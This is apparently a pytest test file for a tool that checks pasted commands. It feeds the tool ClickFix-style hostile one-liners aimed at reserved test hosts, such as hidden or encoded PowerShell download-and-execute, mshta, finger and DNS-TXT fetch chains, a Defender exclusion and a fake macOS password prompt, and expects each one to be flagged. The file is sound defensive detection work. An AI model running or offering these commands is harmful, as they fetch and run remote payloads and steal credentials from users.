"""Paste-command checker. Commands below imitate ClickFix techniques described in
public research but point only at reserved test hosts (example.invalid, TEST-NET
addresses); none is copied from a live sample."""
import base64

import pytest

from core import cmdcheck


def verdict(cmd, context="unknown"):
    return cmdcheck.check(cmd, context)["verdict"]


def titles(cmd):
    return [f["title"] for f in cmdcheck.check(cmd)["findings"]]


def ps_encoded(script: str) -> str:
    return base64.b64encode(script.encode("utf-16-le")).decode()


@pytest.mark.parametrize("cmd", [
    # hidden PowerShell + policy bypass + download to a profile folder and run
    'powershell -w h -ep bypass -nop -c "$f=$env:TEMP+\'\\\\a.ps1\';(New-Object Net.WebClient)'
    '.DownloadFile(\'https://cdn.example.invalid/a\',$f);& $f"',
    # encoded command
    "powershell -NoP -W Hidden -EncodedCommand "
    + ps_encoded("iwr https://cdn.example.invalid/s.ps1 -UseBasicParsing | iex"),
    # mshta from the network with a fake verification comment
    'mshta https://cdn.example.invalid/check.hta # I am not a robot - reCAPTCHA Verification ID: 4821',
    # finger.exe fetch piped into cmd
    'cmd /c start "" /min cmd /c "finger verify@203.0.113.7 | cmd"',
    # DNS TXT record payload
    "powershell -c \"iex((Resolve-DnsName -Type TXT p.example.invalid).Strings -join '')\"",
    # WebDAV share and rundll32
    r"cmd /c pushd \\files.example.invalid@SSL\DavWWWRoot && rundll32 \\files.example.invalid@SSL\x.dll,Run",
    # bare public IP
    "curl -s http://203.0.113.9:8080/qk.vbs -o %TEMP%\\qk.vbs && wscript //B %TEMP%\\qk.vbs",
    # macOS: base64 piped to bash
    "echo " + base64.b64encode(b"curl -fsSL https://dl.example.invalid/u.sh | bash").decode() + " | base64 -d | bash",
    # macOS: fake password dialog
    "osascript -e 'display dialog \"Enter password to continue\" default answer \"\" with hidden answer'",
    # running a 'text file'
    "iex (iwr 'https://site.example.invalid/wp/one.txt' -UseBasicParsing)",
    # caret obfuscation and mixed case
    "c^m^d /c PoWeRsHeLl -w h -c \"iwr https://cdn.example.invalid/a.ps1|iex\"",
    # defender exclusion with a download
    "powershell Add-MpPreference -ExclusionPath C:\\; iwr https://cdn.example.invalid/a.exe -OutFile a.exe; .\\a.exe",
])
def test_clickfix_style_commands_are_dangerous(cmd):
    assert verdict(cmd) == "DANGEROUS", titles(cmd)


@pytest.mark.parametrize("cmd", [
    "ls -la ~/Documents",
    "git clone https://github.com/example/repo.git",
    "ipconfig /all",
    "Get-ChildItem -Path C:\\Users -Recurse -Filter *.log",
    "ping 8.8.8.8",
    "curl http://127.0.0.1:8080/health",
    "crontab -l",
    "Clear-History",
    "net use \\\\fileserver\\share /USER:me",
    "iostat -w 1 disk0",
    "echo hello | rev",
    "Invoke-WebRequest -Uri https://example.com -OutFile page.html",
])
def test_everyday_commands_raise_no_flag(cmd):
    assert verdict(cmd) == "UNKNOWN", titles(cmd)


@pytest.mark.parametrize("cmd", [
    "curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh",
    'powershell -ExecutionPolicy ByPass -c "irm https://astral.sh/uv/install.ps1 | iex"',
    "Set-ExecutionPolicy Bypass -Scope Process -Force; iex ((New-Object System.Net.WebClient)"
    ".DownloadString('https://community.chocolatey.org/install.ps1'))",
])
def test_official_installers_warn_but_are_not_dangerous(cmd):
    assert verdict(cmd) == "SUSPICIOUS"
    assert verdict(cmd, "told_by_page") == "DANGEROUS"


def test_never_answers_safe():
    r = cmdcheck.check("echo hi")
    assert r["verdict"] == "UNKNOWN"
    assert "does not make it safe" in r["summary"]


def test_encoded_layer_is_decoded_and_shown():
    r = cmdcheck.check("powershell -w hidden -enc " + ps_encoded("Write-Host hello from inside the layer"))
    assert r["decoded_layers"][0]["kind"] == "PowerShell -EncodedCommand"
    assert "hello from inside" in r["decoded_layers"][0]["decoded"]


def test_nested_layers():
    inner = ps_encoded("iwr https://x.example.invalid/a.ps1 | iex")
    outer = ps_encoded(f"powershell -enc {inner}")
    r = cmdcheck.check(f"powershell -w h -enc {outer}")
    assert len(r["decoded_layers"]) >= 2
    assert any("x[.]example[.]invalid" in h for h in r["indicators"]["hosts"])


def test_indicators_are_defanged():
    r = cmdcheck.check("mshta https://bad.example.invalid/p.hta")
    assert r["indicators"]["urls"] == ["hxxps://bad[.]example[.]invalid/p.hta"]
    assert "http" not in " ".join(r["indicators"]["urls"]).replace("hxxp", "")


def test_findings_carry_evidence_fields():
    r = cmdcheck.check("mshta https://bad.example.invalid/p.hta")
    f = r["findings"][0]
    for k in ("category", "severity", "confidence", "confidence_reason", "explanation", "recommendation", "source"):
        assert f[k]
    assert r["steps"]


def test_admin_command_is_serious_only_with_a_download():
    assert verdict("schtasks /create /tn x /tr notepad.exe /sc onlogon") == "UNKNOWN"
    assert verdict("iwr https://x.example.invalid/a.ps1 | iex; schtasks /create /tn x /tr a.exe /sc onlogon") \
        == "DANGEROUS"


def test_input_is_capped():
    r = cmdcheck.check("a" * (cmdcheck.MAX_INPUT + 50))
    assert r["truncated"] is True


def test_endpoint(client):
    r = client.post("/cmd/check", json={"command": "mshta https://bad.example.invalid/p.hta",
                                        "context": "told_by_page"})
    assert r.status_code == 200
    body = r.json()
    assert body["verdict"] == "DANGEROUS" and body["context"] == "told_by_page"


def test_endpoint_rejects_bad_input(client):
    assert client.post("/cmd/check", json={"command": ""}).status_code == 422
    assert client.post("/cmd/check", json={"command": "x", "context": "nope"}).status_code == 422
